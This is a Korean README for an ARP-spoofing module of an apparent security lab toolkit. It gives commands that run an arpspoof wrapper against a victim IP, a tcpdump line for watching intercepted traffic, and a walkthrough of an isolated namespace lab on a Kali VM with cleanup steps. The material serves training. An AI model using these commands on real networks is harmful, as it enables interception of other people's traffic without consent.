# arp_spoofing — ARP 스푸핑(중간자, MITM)

LAN 에서 **ARP 에 인증이 없다**는 점을 악용한다. 피해자에게는 "게이트웨이 =
공격자 MAC", 게이트웨이에는 "피해자 = 공격자 MAC" 이라고 위조 ARP 를 반복
주입하면, 둘 사이 트래픽이 공격자를 거쳐 흐른다(MITM). `ip_forward` 를 켜 두므로
피해자는 인터넷이 그대로 되는 것처럼 보인다.

**핵심 도구:** `arpspoof` (dsniff)

## 동작 개요

```
피해자 ─(원래)─▶ 게이트웨이
   │  위조 ARP: "게이트웨이는 나(공격자)"
   ▼
피해자 ──▶ 공격자 ──중계──▶ 게이트웨이 ──▶ 인터넷
           ▲ 위조 ARP: "피해자는 나(공격자)"
```

## 요구 도구

`dsniff`(arpspoof), `ip`. `sudo bash et_check_deps.sh` 로 점검/설치.

## 실행

```bash
# 피해자 IP 만 주면 게이트웨이/인터페이스는 기본 라우트에서 자동 감지
sudo ARP_TARGET=192.168.10.24 bash arp_spoofing/et_arp_spoof.sh

# 전부 지정
sudo ARP_TARGET=192.168.10.24 ARP_GATEWAY=192.168.10.1 ARP_IFACE=eth0 \
     bash arp_spoofing/et_arp_spoof.sh
```

| env | 기본값 | 설명 |
|---|---|---|
| `ARP_TARGET` | (필수) | 피해자 IP |
| `ARP_GATEWAY` | 기본 라우트 게이트웨이 | 게이트웨이 IP |
| `ARP_IFACE` | `interface` > 기본 라우트 NIC | 공격 인터페이스 |

종료는 **Ctrl+C**(또는 `stop`). arpspoof 가 정상 ARP 를 재전송해 피해자/게이트웨이
ARP 테이블을 복구하고, `ip_forward` 도 원래 값으로 되돌린다.

중계되는 트래픽 확인 예:
```bash
sudo tcpdump -i <ARP_IFACE> host <ARP_TARGET>
```

## Kali VM 내부 가상 실습망

[`practice/arp_network.py`](../practice/arp_network.py)는 Kali VM 한 대 안에
별도의 네트워크 네임스페이스 네 개(`client`, `attacker`, `gateway`, `server`)를
만든다. 단말(`client0`)과 공격자(`atk0`)는 게이트웨이 내부 브리지(`br-lan`)에
함께 연결되어 동일한 L2 브로드캐스트 도메인을 공유하며, 서버 구간(`server0` ↔
`server-lan0`)은 point-to-point로 분리된다. 모든 가상 링크는 Kali의 외부
업링크와 완전히 격리된다.

```text
[client]                 [gateway]                      [server]
 client0 ---veth--- cl-br ─┐
                           ├─ br-lan (192.0.2.1/24)
 [attacker]                │
  atk0 ---veth--- atk-br ──┘
                      server-lan0 ---veth--- server0    [server]
```

| 역할 | 인터페이스 | IPv4 주소 |
| --- | --- | --- |
| 가상 단말 | `client0` | `192.0.2.2/24` |
| 가상 공격자 | `atk0` | `192.0.2.3/24` |
| 가상 게이트웨이 | `br-lan` (`cl-br`, `atk-br`) | `192.0.2.1/24` |
| 가상 게이트웨이 | `server-lan0` | `198.51.100.1/24` |
| 테스트 서버 | `server0` | `198.51.100.2/24` |

게이트웨이가 두 서브넷 사이에서 IPv4 패킷을 전달한다. 단말·공격자에는 서버
서브넷 경로를, 서버에는 단말 서브넷 경로를 추가하며, 공격자 네임스페이스는
MITM 중계 시 불필요한 ICMP Redirect를 막도록 `send_redirects=0`으로 설정한다.

1. `ip`와 `sysctl`이 설치된 Kali VM에서 프로젝트 루트로 이동해 실행한다.

   ```bash
   sudo python3 -m practice.arp_network
   ```

   `격리 실습망 준비 완료`가 나오면 이 터미널을 열어 둔다. 역할별
   네임스페이스 이름과 ARP 스푸핑 실행 예시는 실행할 때마다 달라지므로
   출력에서 확인한다.

2. 두 번째 터미널에서 정상 통신과 공격 전 ARP 캐시를 확인한다. 아래 예시
   이름은 첫 번째 터미널에 표시된 네임스페이스 이름으로 바꾼다.

   ```sh
   CLIENT_NS='wfsat-0123456789ab-client'
   ATTACKER_NS='wfsat-0123456789ab-attacker'
   GATEWAY_NS='wfsat-0123456789ab-gateway'

   sudo ip -n "$CLIENT_NS" -4 route get 198.51.100.2
   sudo ip netns exec "$CLIENT_NS" ping -c 3 198.51.100.2
   sudo ip -n "$CLIENT_NS" -4 neigh show dev client0
   ```

   경로에 `via 192.0.2.1`이 표시되고 테스트 서버가 `ping`에 응답하면
   게이트웨이를 통한 왕복 통신이 확인된다. 마지막 명령의 `192.0.2.1` 행에서
   `lladdr` 뒤에 나오는 값이 단말이 학습한 원래 게이트웨이(`br-lan`) MAC 주소다.

3. 세 번째 터미널에서 공격자 네임스페이스 안으로 들어가 `et_arp_spoof.sh`를
   실행한다(첫 번째 터미널에 출력된 예시 명령을 그대로 사용해도 된다).

   ```sh
   sudo ip netns exec "$ATTACKER_NS" env \
     ARP_IFACE=atk0 ARP_GATEWAY=192.0.2.1 ARP_TARGET=192.0.2.2 \
     bash arp_spoofing/et_arp_spoof.sh
   ```

   공격이 동작하는 동안 단말과 게이트웨이의 ARP 캐시가 `atk0` MAC으로 바뀌고,
   `client → server` 통신이 공격자를 거쳐 중계되는 것을 확인할 수 있다.

   ```sh
   # 공격자 MAC 확인
   sudo ip -n "$ATTACKER_NS" link show dev atk0
   # 단말/게이트웨이 ARP 캐시 오염 확인
   sudo ip -n "$CLIENT_NS" -4 neigh show dev client0
   sudo ip -n "$GATEWAY_NS" -4 neigh show dev br-lan
   # 공격자에서 중계되는 ICMP 패킷 확인 (단말에서 ping 실행 시)
   sudo ip netns exec "$ATTACKER_NS" tcpdump -ni atk0 icmp
   ```

4. 세 번째 터미널에서 **Ctrl+C**로 `et_arp_spoof.sh`를 종료하면 정상 ARP가
   재전송되어 ARP 캐시가 복구된다. 마지막으로 첫 번째 터미널에서 **Ctrl+C**를
   눌러 이번 실행에서 만든 네임스페이스와 가상 링크를 정리한다.
   `sudo ip netns list`로 이번 실행에서 표시된 이름이 사라졌는지 확인할 수 있다.

## 게이트웨이 IP–MAC 매핑 비교

**ARP 스푸핑 → 학습**에서 시간과 ARP Reply 번호를 따라 게이트웨이 IP에 보고된 MAC을 확인한다. 정상 구간에서는 기준 MAC이 유지되고, 의심 구간에서는 같은 IP에 두 MAC이 번갈아 관측된다. 표의 값은 각 프레임에서 보고된 주소다. 기기가 실제로 사용한 MAC은 기기의 ARP 테이블이나 연결 자료에서 별도로 확인한다.

## 대시보드 연동

`et_logger.sh` 로 `attack_start` · `client_connected`(피해자) · `attack_stop` 을
기록해 실습 탭 상태/이벤트 카드에 표시된다.

> ⚠️ 본인이 소유하거나 명시적으로 허가받은 격리된 실습 환경에서만 사용할 것.
